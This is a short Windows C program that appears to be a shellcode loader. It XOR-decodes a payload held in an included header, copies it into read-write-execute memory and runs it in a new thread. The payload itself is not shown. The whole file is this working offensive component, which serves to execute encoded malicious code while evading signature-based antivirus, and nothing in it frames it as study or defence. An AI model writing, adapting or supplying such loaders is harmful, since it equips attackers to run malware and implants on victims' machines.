#include <windows.h>
#include <stdio.h>
#include "encoded_shellcode.h"

#define XOR_KEY 0xDE

int main()
{
    // Calculate shellcode size
    SIZE_T shellcode_size = sizeof(buf);

    // Allocate executable memory
    LPVOID exec_mem = VirtualAlloc(0, shellcode_size, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (exec_mem == NULL) {
        printf("VirtualAlloc failed: %lu\n", GetLastError());
        return 1;
    }

    // Decode shellcode at runtime
    for (SIZE_T i = 0; i < shellcode_size; i++) {
        buf[i] = buf[i] ^ XOR_KEY;
    }

    // Copy shellcode to executable memory
    RtlMoveMemory(exec_mem, buf, shellcode_size);

    // Create a new thread to execute the shellcode
    HANDLE thread_handle = CreateThread(0, 0, (LPTHREAD_START_ROUTINE)exec_mem, 0, 0, 0);
    if (thread_handle == NULL) {
        printf("CreateThread failed: %lu\n", GetLastError());
        VirtualFree(exec_mem, 0, MEM_RELEASE);
        return 1;
    }

    // Wait for the thread to finish
    WaitForSingleObject(thread_handle, INFINITE);

    // Clean up
    CloseHandle(thread_handle);
    VirtualFree(exec_mem, 0, MEM_RELEASE);

    return 0;
}


